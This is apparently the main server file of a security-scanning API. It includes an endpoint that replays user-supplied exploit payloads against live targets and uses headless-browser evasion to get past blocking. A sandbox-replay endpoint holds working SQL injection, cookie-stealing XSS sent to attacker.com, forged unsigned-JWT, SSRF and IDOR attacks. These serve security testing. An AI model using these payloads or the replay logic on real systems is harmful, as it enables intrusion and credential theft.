import os
import base64
import json as _json
import socket
import time
import traceback
from collections import defaultdict
from ipaddress import ip_address, ip_network
from urllib.parse import urlparse

from dotenv import load_dotenv
from fastapi import FastAPI, Request, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from pydantic import BaseModel

from server.endpoints.assessments import router as assessments_router
from server.endpoints.deliverables import router as deliverables_router
from server.endpoints.inquiries import router as inquiries_router
from server.endpoints.intelligence import router as intelligence_router

load_dotenv(os.path.join(os.path.dirname(__file__), '..', '..', '.env'))

app = FastAPI(title="Phantom API", version="0.1.0")

# --- CORS: use explicit origins from env, fall back to permissive for local dev ---
_allowed_origins = os.getenv("ALLOWED_ORIGINS", "*").split(",")
app.add_middleware(
    CORSMiddleware,
    allow_origins=[o.strip() for o in _allowed_origins],
    allow_credentials=bool(os.getenv("ALLOWED_ORIGINS")),
    allow_methods=["*"],
    allow_headers=["*"],
)


# --- Global exception handler — never leak stack traces to clients ---
@app.exception_handler(Exception)
async def global_exception_handler(request: Request, exc: Exception):
    print(f"[unhandled-error] {request.method} {request.url.path}: {exc}", flush=True)
    traceback.print_exc()
    return JSONResponse(status_code=500, content={"detail": "Internal server error"})


# --- Simple in-memory rate limiter (per-IP, per-minute) ---
_rate_limit = int(os.getenv("RATE_LIMIT_PER_MINUTE", "30"))
_rate_buckets: dict[str, list[float]] = defaultdict(list)


@app.middleware("http")
async def rate_limit_middleware(request: Request, call_next):
    if request.url.path in ("/health", "/docs", "/openapi.json"):
        return await call_next(request)

    client_ip = request.client.host if request.client else "unknown"
    now = time.time()
    window = 60.0

    # Prune old entries
    bucket = _rate_buckets[client_ip]
    _rate_buckets[client_ip] = [t for t in bucket if now - t < window]

    if len(_rate_buckets[client_ip]) >= _rate_limit:
        return JSONResponse(status_code=429, content={"detail": "Rate limit exceeded. Try again later."})

    _rate_buckets[client_ip].append(now)
    return await call_next(request)


# --- Optional API key auth ---
_api_key = os.getenv("PHANTOM_API_KEY", "")


@app.middleware("http")
async def check_api_key(request: Request, call_next):
    if _api_key and request.url.path not in ("/health", "/docs", "/openapi.json"):
        provided = request.headers.get("X-API-Key", "")
        if provided != _api_key:
            return JSONResponse(status_code=401, content={"detail": "Invalid or missing API key"})
    return await call_next(request)


# --- SSRF protection ---
_BLOCKED_NETWORKS = [
    ip_network("10.0.0.0/8"),
    ip_network("172.16.0.0/12"),
    ip_network("192.168.0.0/16"),
    ip_network("127.0.0.0/8"),
    ip_network("169.254.0.0/16"),
    ip_network("0.0.0.0/8"),
    ip_network("::1/128"),
    ip_network("fc00::/7"),
    ip_network("fe80::/10"),
]


def validate_url_not_internal(url: str) -> str:
    """Verify that a URL does not target internal or private networks.

    Returns the validated URL or raises ValueError.
    """
    parsed = urlparse(url)
    hostname = parsed.hostname
    if not hostname:
        raise ValueError("No hostname in URL")

    if parsed.scheme not in ("http", "https"):
        raise ValueError(f"Scheme '{parsed.scheme}' not allowed")

    try:
        addr = ip_address(hostname)
        if any(addr in net for net in _BLOCKED_NETWORKS):
            raise ValueError(f"Access to internal address {hostname} is blocked")
    except ValueError as e:
        if "blocked" in str(e):
            raise
        try:
            resolved = socket.getaddrinfo(hostname, None, socket.AF_UNSPEC, socket.SOCK_STREAM)
            for family, _, _, _, sockaddr in resolved:
                addr = ip_address(sockaddr[0])
                if any(addr in net for net in _BLOCKED_NETWORKS):
                    raise ValueError(f"Hostname {hostname} resolves to blocked address {addr}")
        except socket.gaierror:
            pass

    return url

# Register route modules
app.include_router(assessments_router, prefix="/scans", tags=["assessments"])
app.include_router(deliverables_router, prefix="/reports", tags=["deliverables"])
app.include_router(intelligence_router, prefix="/findings", tags=["intelligence"])
app.include_router(inquiries_router, prefix="/sessions", tags=["inquiries"])


@app.get("/health")
async def health():
    return {"status": "ok", "service": "phantom"}


# --- Proof artifact serving ---
from fastapi.responses import FileResponse
from pathlib import Path

_PROOF_DIR = Path(__file__).parent.parent / "proofs"


@app.get("/proofs/{assessment_id}/vuln_{index}/video")
async def get_proof_video(assessment_id: str, index: int):
    """Serve the recorded Playwright proof video for an issue."""
    video_dir = _PROOF_DIR / assessment_id / f"vuln_{index}_video"
    if not video_dir.exists():
        raise HTTPException(status_code=404, detail="No video found")
    videos = list(video_dir.glob("*.webm"))
    if not videos:
        raise HTTPException(status_code=404, detail="No video found")
    return FileResponse(videos[0], media_type="video/webm")


@app.get("/proofs/{assessment_id}/vuln_{index}/{phase}.png")
async def get_proof_screenshot(assessment_id: str, index: int, phase: str):
    """Serve before/after proof screenshots."""
    if phase not in ("before", "after"):
        raise HTTPException(status_code=400, detail="Phase must be 'before' or 'after'")
    path = _PROOF_DIR / assessment_id / f"vuln_{index}_{phase}.png"
    if not path.exists():
        raise HTTPException(status_code=404, detail="Screenshot not found")
    return FileResponse(path, media_type="image/png")


class ReplayRequest(BaseModel):
    targetUrl: str
    endpoint: str = "/"
    method: str = "GET"
    payload: str = ""


@app.post("/poc/replay")
async def poc_replay(body: ReplayRequest):
    """Replay the exact exploit payload against the real target."""
    import httpx

    target_url = body.targetUrl.rstrip("/")
    endpoint   = body.endpoint
    method     = body.method.upper()
    payload    = body.payload

    result: dict = {"success": False}
    t0 = time.time()

    BROWSER_HEADERS = {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
    }

    try:
        if endpoint.startswith("http://") or endpoint.startswith("https://"):
            base_url = endpoint
        else:
            base_url = target_url + endpoint

        try:
            validate_url_not_internal(base_url)
        except ValueError as e:
            result["error"] = f"URL blocked: {e}"
            result["durationMs"] = int((time.time() - t0) * 1000)
            return result

        async with httpx.AsyncClient(timeout=10, follow_redirects=True,
                                     verify=False, headers=BROWSER_HEADERS) as client:

            if method == "GET":
                if payload and "=" in payload and not payload.lstrip().startswith("<"):
                    full_url = f"{base_url}?{payload}"
                else:
                    full_url = base_url
                result["curl"] = f"curl -A 'Chrome/124' '{full_url}'"
                result["iframeUrl"] = full_url
                resp = await client.get(full_url)

            elif method == "POST":
                full_url = base_url
                result["iframeUrl"] = base_url
                if payload.lstrip().startswith("{"):
                    result["curl"] = f"curl -X POST '{full_url}' -H 'Content-Type: application/json' -d '{payload}'"
                    resp = await client.post(full_url, content=payload,
                                            headers={"Content-Type": "application/json"})
                else:
                    form: dict = {}
                    for part in payload.split("&"):
                        if "=" in part:
                            k, v = part.split("=", 1)
                            form[k.strip()] = v.strip()
                    result["curl"] = f"curl -X POST '{full_url}' -d '{payload}'"
                    resp = await client.post(full_url, data=form)
            else:
                result["error"] = f"unsupported method: {method}"
                result["durationMs"] = int((time.time() - t0) * 1000)
                return result

            result["statusCode"]      = resp.status_code
            result["responseBody"]    = resp.text[:1000]
            result["responseHeaders"] = dict(resp.headers)
            result["requestHeaders"]  = dict(resp.request.headers)
            result["success"]         = resp.status_code < 500

            if resp.status_code == 403:
                pw_result = await _playwright_replay(full_url, method, payload)
                if pw_result and pw_result.get("statusCode") != 403:
                    result["statusCode"]      = pw_result["statusCode"]
                    result["responseBody"]    = pw_result["responseBody"]
                    result["responseHeaders"] = pw_result["responseHeaders"]
                    result["success"]         = pw_result["statusCode"] < 500
                    result["replayedWith"]    = "headless"

    except Exception as e:
        result["error"] = "Request failed. Check server logs for details."
        print(f"[poc-replay] Error: {e}", flush=True)

    result["durationMs"] = int((time.time() - t0) * 1000)
    return result


async def _playwright_replay(url: str, method: str, payload: str) -> dict | None:
    """Retry a request using headless Chromium to bypass TLS fingerprinting."""
    try:
        from playwright.async_api import async_playwright
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True)
            context = await browser.new_context()
            try:
                if method == "GET":
                    page = await context.new_page()
                    response = await page.goto(url, wait_until="domcontentloaded", timeout=15000)
                    return {
                        "statusCode":      response.status,
                        "responseHeaders": dict(await response.all_headers()),
                        "responseBody":    (await page.content())[:1000],
                    }
                else:
                    if payload.lstrip().startswith("{"):
                        api_resp = await context.request.post(
                            url, data=payload,
                            headers={"Content-Type": "application/json"})
                    else:
                        form: dict = {}
                        for part in payload.split("&"):
                            if "=" in part:
                                k, v = part.split("=", 1)
                                form[k.strip()] = v.strip()
                        api_resp = await context.request.post(url, form=form)
                    return {
                        "statusCode":      api_resp.status,
                        "responseHeaders": dict(api_resp.headers),
                        "responseBody":    (await api_resp.text())[:1000],
                    }
            finally:
                await browser.close()
    except Exception as e:
        print(f"[playwright_replay] {e}")
        return None


class SandboxReplayRequest(BaseModel):
    category: str


@app.post("/sandbox/replay")
async def sandbox_replay(body: SandboxReplayRequest):
    """Execute a real exploit against the local sandbox and return the raw HTTP exchange."""
    import httpx

    category = body.category

    def _host(svc: str, default: str) -> str:
        return os.getenv(f"SANDBOX_HOST_{svc.upper()}", default)

    SANDBOX_URLS = {
        "SSRF": f"http://{_host('SSRF', 'ssrf-sandbox')}:4002",
        "SQLi": f"http://{_host('SQLI', 'sqli-sandbox')}:4001",
        "XSS":  f"http://{_host('XSS',  'xss-sandbox')}:4003",
        "Auth": f"http://{_host('AUTH', 'auth-sandbox')}:4004",
        "IDOR": f"http://{_host('IDOR', 'idor-sandbox')}:4005",
    }

    SSRF_INTERNAL = os.getenv("SSRF_INTERNAL_HOST", "ssrf-internal")

    def _b64url(s: str) -> str:
        return base64.urlsafe_b64encode(s.encode()).rstrip(b"=").decode()

    def _forge_jwt(payload: dict) -> str:
        h = _b64url(_json.dumps({"alg": "none", "typ": "JWT"}))
        p = _b64url(_json.dumps(payload))
        return f"{h}.{p}."

    result: dict = {"category": category, "success": False}
    t0 = time.time()

    try:
        async with httpx.AsyncClient(timeout=8) as client:

            if category == "SSRF":
                internal = f"http://{SSRF_INTERNAL}:8080/credentials"
                sandbox_url = f"{SANDBOX_URLS['SSRF']}/callback"
                result["curl"] = f"curl '{sandbox_url}?url={internal}'"
                result["method"] = "GET"
                result["url"] = f"{sandbox_url}?url={internal}"
                resp = await client.get(sandbox_url, params={"url": internal})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200 and "aws_access_key_id" in resp.text

            elif category == "SQLi":
                payload_str = "admin' OR '1'='1' --"
                url = f"{SANDBOX_URLS['SQLi']}/login"
                result["curl"] = f"curl -X POST '{url}' -d \"username={payload_str}&password=x\""
                result["method"] = "POST"
                result["url"] = url
                result["requestBody"] = f"username={payload_str}&password=x"
                resp = await client.post(url, data={"username": payload_str, "password": "x"})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200 and "token" in resp.text

            elif category == "XSS":
                xss = "<script>document.write('<img src=x onerror=fetch(`http://attacker.com/steal?c='+document.cookie+'`)>')</script>"
                url = f"{SANDBOX_URLS['XSS']}/search"
                result["curl"] = f"curl '{url}?q={xss[:60]}...'"
                result["method"] = "GET"
                result["url"] = f"{url}?q={xss}"
                resp = await client.get(url, params={"q": xss})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text[:600]
                result["success"] = resp.status_code == 200 and "<script>" in resp.text

            elif category == "Auth":
                token = _forge_jwt({"sub": "user", "role": "admin", "iat": int(time.time())})
                url = f"{SANDBOX_URLS['Auth']}/admin"
                result["curl"] = f"curl '{url}' -H 'Authorization: Bearer {token[:50]}...'"
                result["method"] = "GET"
                result["url"] = url
                result["requestHeaders"] = {"Authorization": f"Bearer {token}"}
                resp = await client.get(url, headers={"Authorization": f"Bearer {token}"})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200

            elif category == "IDOR":
                base = f"{SANDBOX_URLS['IDOR']}/api/users"
                result["curl"] = f"curl '{base}/1' '{base}/2' '{base}/3' '{base}/4'"
                result["method"] = "GET"
                result["url"] = f"{base}/{{id}}"
                records = []
                for uid in range(1, 5):
                    r = await client.get(f"{base}/{uid}")
                    if r.status_code == 200:
                        records.append(r.json())
                result["statusCode"] = 200 if records else 403
                result["responseBody"] = _json.dumps(records, indent=2)
                result["success"] = len(records) > 1

            else:
                result["error"] = f"Unknown category: {category}"

    except Exception as e:
        result["error"] = "Sandbox replay failed. Check server logs for details."
        print(f"[sandbox-replay] Error: {e}", flush=True)

    result["durationMs"] = int((time.time() - t0) * 1000)
    return result
